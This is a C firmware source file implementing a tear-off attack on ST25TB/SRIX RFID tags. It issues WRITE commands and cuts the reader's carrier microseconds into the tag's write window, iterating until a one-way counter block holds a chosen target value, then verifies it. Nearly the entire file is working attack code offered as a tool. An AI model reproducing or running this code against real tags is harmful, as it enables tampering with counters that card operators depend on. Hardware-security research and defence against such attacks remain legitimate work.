/* SPDX-License-Identifier: GPL-3.0-only
 *
 * ST25TB / SRIX counter tear-off attack. Ported from SecLabz/ChameleonUnleashed
 * st25tb_tearoff.c: the search loop (st25tb_tearoff_run) and the candidate
 * generator next_value() are VERBATIM (next_value host-KAT'd 10/10). The RF leaf
 * functions below replace cuu's hf_radio layer with nieldk's nfcb_reader carrier
 * control -- st25tb_tearoff_write_selected() rides nfcb_tearoff_write() (TX the
 * WRITE in one radio timeslot, cut the carrier delay_us into the tag's Tw), and
 * field restore/power-cycle ride nfcb_tearoff_field_on/_off(). The caller opens
 * the field (nfcb_open) before st25tb_tearoff_run() and closes it after.
 *
 * Compiled only when ENABLE_ST25TB_TEAROFF=1 (which requires ENABLE_HF14B_SCAN=1).
 */
#include "st25tb_tearoff.h"
#include "nfcb_reader.h"
#include "app_status.h"
#include "bsp_delay.h"
#include "bsp_wdt.h"
#include "nrf.h"
#include <stdlib.h>
#include <string.h>

/* cuu-only status our nfcb transport never returns; the verbatim read_block()
 * below tests for it, so define it as an unreachable sentinel to keep that code
 * byte-faithful (our st25tb_tearoff_read returns HF_TAG_OK / HF_TAG_NO / ERR_STAT). */
#ifndef STATUS_BUSY
#define STATUS_BUSY 0xffffu
#endif

/* ST25TB protocol constants (mirror st25tb_reader.c). */
enum {
    ST25TB_INITIATE = 0x06,
    ST25TB_SELECT = 0x0e,
    ST25TB_GET_UID = 0x0b,
    ST25TB_RESET_INVENTORY = 0x0c,
    ST25TB_READ_BLOCK = 0x08,
    ST25TB_WRITE_BLOCK = 0x09,
};
enum {
    ST25TB_UID_BYTES = 8,
    ST25TB_BLOCK_BYTES = 4,
    ST25TB_CHIP_ID_REPLY_BYTES = 3,
    ST25TB_BLOCK_REPLY_BYTES = 6,
    ST25TB_UID_REPLY_BYTES = 10,
};
#define ST25TB_SHORT_IQ_SAMPLES 2048u
#define ST25TB_UID_IQ_SAMPLES 3072u
#define ST25TB_TEAROFF_FIELD_CYCLE_MS 2u   /* carrier-down time in a power-cycle reset */

static uint16_t failure_status(void) {
    return nfcb_spi_ok() ? STATUS_HF_TAG_NO : STATUS_HF_ERR_STAT;
}

/* --- RF leaf functions: the names the verbatim loop below calls --- */

static uint32_t hf_radio_tearoff_last_off_cycles;

/* The run tracks its own duration (expired() below); no secondary deadline. */
static bool hf_radio_expired(void) { return false; }

/* Bring the carrier back up if a cut left it down; the re-power is what a moved
 * tag or a transient failure needs before re-selecting. */
static bool hf_radio_recover(void) {
    if (!nfcb_field_is_on())
        nfcb_tearoff_field_on(&hf_radio_tearoff_last_off_cycles);
    return true;
}

/* Power-cycle the carrier to re-power the tag (used between stable-read passes). */
static bool hf_radio_tearoff_reset(void) {
    if (nfcb_field_is_on())
        nfcb_tearoff_field_off();
    bsp_delay_ms(ST25TB_TEAROFF_FIELD_CYCLE_MS);
    nfcb_tearoff_field_on(&hf_radio_tearoff_last_off_cycles);
    return true;
}

/* INITIATE -> SELECT -> GET_UID, assuming the field is up. Fills uid[8]
 * (family-first) and chip_id. Mirrors st25tb_reader.c's activation. */
static uint16_t st25tb_select(uint8_t uid[ST25TB_UID_BYTES], uint8_t *chip_id) {
    uint8_t frame[2], reply[ST25TB_UID_REPLY_BYTES];
    frame[0] = ST25TB_INITIATE;
    frame[1] = 0;
    nfcb_depth(true);
    bool found = nfcb_pcd_exchange(frame, 2, ST25TB_SHORT_IQ_SAMPLES, ST25TB_CHIP_ID_REPLY_BYTES, reply);
    if (!found && nfcb_spi_ok()) {
        uint8_t reset = ST25TB_RESET_INVENTORY;
        nfcb_pcd_exchange(&reset, 1, ST25TB_SHORT_IQ_SAMPLES, ST25TB_CHIP_ID_REPLY_BYTES, reply);
        nfcb_depth(false);
        found = nfcb_pcd_exchange(frame, 2, ST25TB_SHORT_IQ_SAMPLES, ST25TB_CHIP_ID_REPLY_BYTES, reply);
    }
    if (!found) return failure_status();
    uint8_t chip = reply[0];
    frame[0] = ST25TB_SELECT;
    frame[1] = chip;
    if (!nfcb_pcd_exchange(frame, 2, ST25TB_SHORT_IQ_SAMPLES, ST25TB_CHIP_ID_REPLY_BYTES, reply) ||
            reply[0] != chip)
        return failure_status();
    frame[0] = ST25TB_GET_UID;
    if (!nfcb_pcd_exchange(frame, 1, ST25TB_UID_IQ_SAMPLES, ST25TB_UID_REPLY_BYTES, reply))
        return failure_status();
    for (unsigned i = 0; i < ST25TB_UID_BYTES; i++)
        uid[i] = reply[ST25TB_UID_BYTES - 1 - i];
    *chip_id = chip;
    return STATUS_HF_TAG_OK;
}

static uint16_t st25tb_read_block_once(uint8_t block, uint8_t out4[ST25TB_BLOCK_BYTES]) {
    uint8_t frame[2] = {ST25TB_READ_BLOCK, block};
    uint8_t reply[ST25TB_BLOCK_REPLY_BYTES];
    if (!nfcb_pcd_exchange(frame, 2, ST25TB_SHORT_IQ_SAMPLES, ST25TB_BLOCK_REPLY_BYTES, reply))
        return failure_status();
    memcpy(out4, reply, ST25TB_BLOCK_BYTES);
    return STATUS_HF_TAG_OK;
}

/* Re-power the field if a cut left it down, then SELECT (optionally checking the
 * UID) and read the target block. */
static uint16_t st25tb_tearoff_read(const uint8_t expected_uid[ST25TB_UID_BYTES], bool verify_uid,
        uint8_t block, uint8_t value[ST25TB_BLOCK_BYTES], uint8_t *stage) {
    *stage = 0;
    if (!nfcb_field_is_on())
        nfcb_tearoff_field_on(&hf_radio_tearoff_last_off_cycles);
    uint8_t uid[ST25TB_UID_BYTES], chip;
    uint16_t status = st25tb_select(uid, &chip);
    if (status != STATUS_HF_TAG_OK) return status;
    if (verify_uid && memcmp(uid, expected_uid, ST25TB_UID_BYTES)) return STATUS_HF_TAG_NO;
    *stage = 1;
    return st25tb_read_block_once(block, value);
}

/* TX the WRITE and cut the carrier delay_us into the tag's write window. */
static bool st25tb_tearoff_write_selected(uint8_t block, const uint8_t value[ST25TB_BLOCK_BYTES],
        uint32_t delay_us, uint32_t *request_to_write_cycles) {
    uint8_t cmd[2 + ST25TB_BLOCK_BYTES] =
        {ST25TB_WRITE_BLOCK, block, value[0], value[1], value[2], value[3]};
    return nfcb_tearoff_write(cmd, sizeof(cmd), delay_us, request_to_write_cycles);
}

static void st25tb_reset_inventory(void) {
    if (!nfcb_field_is_on()) return;
    uint8_t reset = ST25TB_RESET_INVENTORY;
    uint8_t reply[ST25TB_CHIP_ID_REPLY_BYTES];
    nfcb_pcd_exchange(&reset, 1, ST25TB_SHORT_IQ_SAMPLES, ST25TB_CHIP_ID_REPLY_BYTES, reply);
}

/* ======================================================================
 * Everything below is VERBATIM from ChameleonUnleashed st25tb_tearoff.c
 * (search loop + next_value generator), bound to the leaf functions above.
 * ====================================================================== */

#define ST25TB_TEAROFF_RETRIES 30u
#define ST25TB_TEAROFF_FAST_READS 6u
#define ST25TB_TEAROFF_SLOW_READS 2u
#define ST25TB_TEAROFF_READ_ATTEMPTS 3u
#define ST25TB_TEAROFF_SERVICE_INTERVAL_MS 50u
#define ST25TB_TEAROFF_VERIFY_WRITE_US 6000u
#define ST25TB_TEAROFF_STABLE_READ_PAUSE_MS 2000u
#define ST25TB_TEAROFF_DIRECT_DECREMENT_BELOW 0xffffu
#define ST25TB_TEAROFF_HIGH_NIBBLE_MASK 0xf0000000u
/* DWT counts core cycles at the existing 64 MHz CPU frequency. */
#define CPU_CYCLES_PER_MS 64000u
#define RECOVERY_LOG_INTERVAL_CYCLES (1000u * CPU_CYCLES_PER_MS)

typedef struct {
    const st25tb_tearoff_request_t *request;
    st25tb_tearoff_result_t result;
    uint32_t last_check;
    uint32_t last_recovery_log;
    uint64_t elapsed;
    bool uid_verified;
} run_t;

static uint32_t decode(const uint8_t value[4]) {
    return (uint32_t)value[0] | (uint32_t)value[1] << 8 |
           (uint32_t)value[2] << 16 | (uint32_t)value[3] << 24;
}

static void encode(uint32_t value, uint8_t bytes[4]) {
    for (unsigned i = 0; i < 4; i++) bytes[i] = value >> (i * 8);
}

static void log_progress(run_t *run, uint8_t kind, uint32_t value,
        uint32_t delay_us) {
    if (run->request->progress)
        run->request->progress(kind, value, delay_us);
}

#define ST25TB_TEAROFF_START_US 130u

static uint32_t next_value(uint32_t current, bool randomness,
        uint32_t random_word) {
    uint32_t value = 0;
    if (current < ST25TB_TEAROFF_DIRECT_DECREMENT_BELOW) return current ? current - 1 : 0;
    for (int index = 31; index >= 0; index--) {
        if (!value && (current & (1u << index))) {
            value = UINT32_MAX >> (31 - index);
            index--;
        }
        if (index >= 0 && value && !(current & (1u << index))) {
            index++;
            value &= ~(1u << index);
            if (randomness && value < ST25TB_TEAROFF_HIGH_NIBBLE_MASK && index > 1)
                value ^= 1u << (random_word % (unsigned)index);
            return value;
        }
    }
    return value ? value - 1 : 0;
}

static bool expired(run_t *run) {
    bsp_wdt_feed();
    if (run->request->service) run->request->service();
    if (run->request->cancelled && run->request->cancelled()) {
        run->result.outcome = ST25TB_TEAROFF_CANCELLED;
        return true;
    }
    uint32_t now = DWT->CYCCNT;
    run->elapsed += (uint32_t)(now - run->last_check);
    run->last_check = now;
    if (run->elapsed >= (uint64_t)run->request->duration_ms * CPU_CYCLES_PER_MS ||
        hf_radio_expired()) {
        run->result.outcome = ST25TB_TEAROFF_DURATION_EXPIRED;
        return true;
    }
    return false;
}

static void recover(run_t *run) {
    uint32_t now = DWT->CYCCNT;
    if (run->result.valid &&
            (!run->last_recovery_log || now - run->last_recovery_log >= RECOVERY_LOG_INTERVAL_CYCLES)) {
        /* Reuse the established status event so older hosts keep streaming. */
        log_progress(run, ST25TB_TEAROFF_LOG_INITIAL, run->result.value, 0);
        run->last_recovery_log = now;
    }
    if (hf_radio_recover())
        st25tb_reset_inventory();
    /* A moved tag or a transient radio failure must re-establish identity. */
    run->uid_verified = false;
}

static bool read_block(run_t *run, uint32_t *value) {
    uint8_t bytes[4];
    for (;;) {
        for (unsigned attempt = 0; attempt < ST25TB_TEAROFF_READ_ATTEMPTS; attempt++) {
            if (expired(run)) return false;
            uint8_t stage = 0;
            uint16_t status = st25tb_tearoff_read(run->request->uid, !run->uid_verified,
                                               run->request->block, bytes, &stage);
            run->result.read_stage = stage;
            run->result.read_status = status;
            if (run->result.read_attempts < UINT8_MAX) run->result.read_attempts++;
            if (status == STATUS_HF_TAG_OK) {
                run->uid_verified = true;
                *value = decode(bytes);
                run->result.value = *value;
                run->result.valid = true;
                if (expired(run)) return false;
                run->result.outcome = ST25TB_TEAROFF_UNSUPPORTED;
                return true;
            }
            if (status == STATUS_BUSY) {
                run->result.outcome = ST25TB_TEAROFF_DURATION_EXPIRED;
                return false;
            }
            run->uid_verified = false;
        }
        if (expired(run)) return false;
        recover(run);
    }
}

static bool write_block(run_t *run, uint32_t value, uint32_t delay_us) {
    if (expired(run)) return false;
    uint8_t bytes[4];
    uint32_t cycles = 0;
    encode(value, bytes);
    bool written = st25tb_tearoff_write_selected(run->request->block, bytes,
                                               delay_us, &cycles);
    run->result.request_to_off_cycles = cycles;
    run->result.off_to_on_cycles = hf_radio_tearoff_last_off_cycles;
    if (!written) {
        run->uid_verified = false;
        run->result.outcome = ST25TB_TEAROFF_TRANSPORT_ERROR;
        return false;
    }
    return true;
}

static bool reset_field(run_t *run) {
    for (;;) {
        if (expired(run)) return false;
        if (hf_radio_tearoff_reset()) return true;
        recover(run);
    }
}

static bool wait_ms(run_t *run, unsigned milliseconds) {
    while (milliseconds) {
        if (expired(run)) {
            return false;
        }
        unsigned step = milliseconds > ST25TB_TEAROFF_SERVICE_INTERVAL_MS
            ? ST25TB_TEAROFF_SERVICE_INTERVAL_MS : milliseconds;
        uint32_t started = run->request->timing ? DWT->CYCCNT : 0;
        bsp_delay_ms(step);
        if (run->request->timing)
            run->result.pause_cycles += DWT->CYCCNT - started;
        milliseconds -= step;
    }
    return true;
}

static bool write_verify(run_t *run, uint32_t target,
        uint32_t *read_back) {
    for (unsigned i = 0; *read_back != target && i < ST25TB_TEAROFF_RETRIES; i++) {
        if (!write_block(run, target, ST25TB_TEAROFF_VERIFY_WRITE_US)) {
            if (run->result.outcome != ST25TB_TEAROFF_TRANSPORT_ERROR ||
                    !read_block(run, read_back)) return false;
            continue;
        }
        if (!read_block(run, read_back)) return false;
        if (*read_back == target)
            log_progress(run, ST25TB_TEAROFF_LOG_WRITE_VERIFIED, target, ST25TB_TEAROFF_VERIFY_WRITE_US);
    }
    return *read_back == target;
}

static bool check_stable(run_t *run, uint32_t expected,
        unsigned repeats, unsigned pause_ms, uint32_t *read_back) {
    for (unsigned i = 0; i < repeats; i++) {
        if (!wait_ms(run, pause_ms)) return false;
        if (!reset_field(run)) return false;
        if (!read_block(run, read_back)) return false;
        if (*read_back != expected) return false;
    }
    return true;
}

static bool target_stable(run_t *run, uint32_t *read_back) {
    bool near_max = run->request->target > (UINT32_MAX - 2u);
    if (!check_stable(run, run->request->target,
            near_max ? ST25TB_TEAROFF_FAST_READS : ST25TB_TEAROFF_SLOW_READS,
            0, read_back)) return false;
    return !near_max || check_stable(run, run->request->target,
        ST25TB_TEAROFF_SLOW_READS, ST25TB_TEAROFF_STABLE_READ_PAUSE_MS, read_back);
}

static bool consolidate(run_t *run, uint32_t current,
        uint32_t target, uint32_t *read_back) {
    uint32_t consolidation = target <= UINT32_MAX - 2 && current >= target + 2
                                 ? target + 2 : current;
    if (consolidation < 2 ||
            !write_verify(run, consolidation - 1, read_back)) return false;
    if (*read_back != (UINT32_MAX - 1u) || target == (UINT32_MAX - 2u)) {
        if (!write_verify(run, consolidation - 2, read_back)) return false;
    }
    if (target > (UINT32_MAX - 2u) && *read_back > (UINT32_MAX - 2u)) {
        if (!check_stable(run, *read_back,
                ST25TB_TEAROFF_FAST_READS, 0, read_back)) return false;
        if (!check_stable(run, *read_back,
                ST25TB_TEAROFF_SLOW_READS, ST25TB_TEAROFF_STABLE_READ_PAUSE_MS, read_back)) return false;
    }
    return true;
}

static void adjust_delay(uint32_t *delay_us,
        uint32_t start_us, uint8_t adjustment_us) {
    if (*delay_us > start_us) *delay_us -= adjustment_us;
}

st25tb_tearoff_result_t st25tb_tearoff_run(const st25tb_tearoff_request_t *request) {
    run_t run = {.request = request, .result = {.outcome = ST25TB_TEAROFF_UNSUPPORTED},
                 .last_check = DWT->CYCCNT};
    uint32_t current;
    if (!read_block(&run, &current)) return run.result;
    run.result.initial_valid = true;
    run.result.initial_value = current;
    if (request->progress)
        request->progress(ST25TB_TEAROFF_LOG_INITIAL, current, 0);
    if (current < ST25TB_TEAROFF_FLOOR) return run.result;
    if (request->reset_check) {
        if (request->target != current) return run.result;
        bool reset = reset_field(&run);
        run.result.off_to_on_cycles = hf_radio_tearoff_last_off_cycles;
        if (!reset) return run.result;
        uint32_t observed;
        if (!read_block(&run, &observed)) return run.result;
        if (observed == current) run.result.outcome = ST25TB_TEAROFF_SUCCESS;
        return run.result;
    }
    if (current == request->target) {
        if (target_stable(&run, &current)) {
            run.result.outcome = ST25TB_TEAROFF_SUCCESS;
            return run.result;
        }
        if (run.result.outcome != ST25TB_TEAROFF_UNSUPPORTED) return run.result;
        current = run.result.value;
        if (current < ST25TB_TEAROFF_FLOOR) return run.result;
    }
    uint32_t candidate = next_value(current, false, 0);
    uint32_t start_us = ST25TB_TEAROFF_START_US;
    uint32_t delay_us = start_us;
    uint32_t last_consolidated = current;
    bool trigger = true;
    for (;;) {
        if (candidate < ST25TB_TEAROFF_FLOOR) {
            run.result.outcome = ST25TB_TEAROFF_UNSUPPORTED;
            return run.result;
        }
        uint32_t observed;
        bool retrying = false;
        if (!write_block(&run, candidate, delay_us)) {
            if (run.result.outcome != ST25TB_TEAROFF_TRANSPORT_ERROR ||
                    !read_block(&run, &observed)) return run.result;
            retrying = true;
        } else if (!read_block(&run, &observed)) return run.result;
        if (observed == request->target) {
            if (target_stable(&run, &observed)) {
                run.result.outcome = ST25TB_TEAROFF_SUCCESS;
                return run.result;
            }
            if (run.result.outcome != ST25TB_TEAROFF_UNSUPPORTED) return run.result;
            observed = run.result.value;
        }
        if (observed > current) {
            if (observed >= (UINT32_MAX - 1u) ||
                    (observed >= 2 && observed - 2 >= request->target) ||
                    observed != last_consolidated ||
                    (observed & ST25TB_TEAROFF_HIGH_NIBBLE_MASK) > (current & ST25TB_TEAROFF_HIGH_NIBBLE_MASK)) {
                uint32_t consolidated = observed;
                bool verified = consolidate(&run, observed,
                                                                request->target, &consolidated);
                if (verified && consolidated == request->target) {
                    run.result.outcome = ST25TB_TEAROFF_SUCCESS;
                    return run.result;
                }
                if (run.result.outcome == ST25TB_TEAROFF_TAG_LOST ||
                        run.result.outcome == ST25TB_TEAROFF_CANCELLED ||
                        run.result.outcome == ST25TB_TEAROFF_DURATION_EXPIRED ||
                        run.result.outcome == ST25TB_TEAROFF_TRANSPORT_ERROR) return run.result;
                log_progress(&run, ST25TB_TEAROFF_LOG_ADVANCED,
                                   observed, delay_us);
                current = run.result.value;
                if (!retrying && observed != last_consolidated)
                    adjust_delay(&delay_us, start_us, request->adjustment_us);
                last_consolidated = observed;
                candidate = next_value(current, false, 0);
                trigger = true;
            }
        } else if (observed == candidate) {
            log_progress(&run, ST25TB_TEAROFF_LOG_CANDIDATE,
                               observed, delay_us);
            candidate = next_value(observed, trigger,
                                                 trigger ? (uint32_t)rand() : 0);
            trigger = !trigger;
            current = observed;
            if (!retrying)
                adjust_delay(&delay_us, start_us, request->adjustment_us);
        } else if (observed < candidate) {
            log_progress(&run, ST25TB_TEAROFF_LOG_LOWER,
                               observed, delay_us);
            candidate = next_value(observed, false, 0);
            current = observed;
            trigger = true;
            if (!retrying)
                adjust_delay(&delay_us, start_us, request->adjustment_us);
        }
        if (!retrying) delay_us++;
    }
}

st25tb_tearoff_result_t st25tb_tearoff_execute(const st25tb_tearoff_request_t *request) {
    st25tb_tearoff_result_t result = {.outcome = ST25TB_TEAROFF_TRANSPORT_ERROR};
    if (!nfcb_open()) {
        nfcb_close();
        return result;
    }
    result = st25tb_tearoff_run(request);
    nfcb_close();
    return result;
}
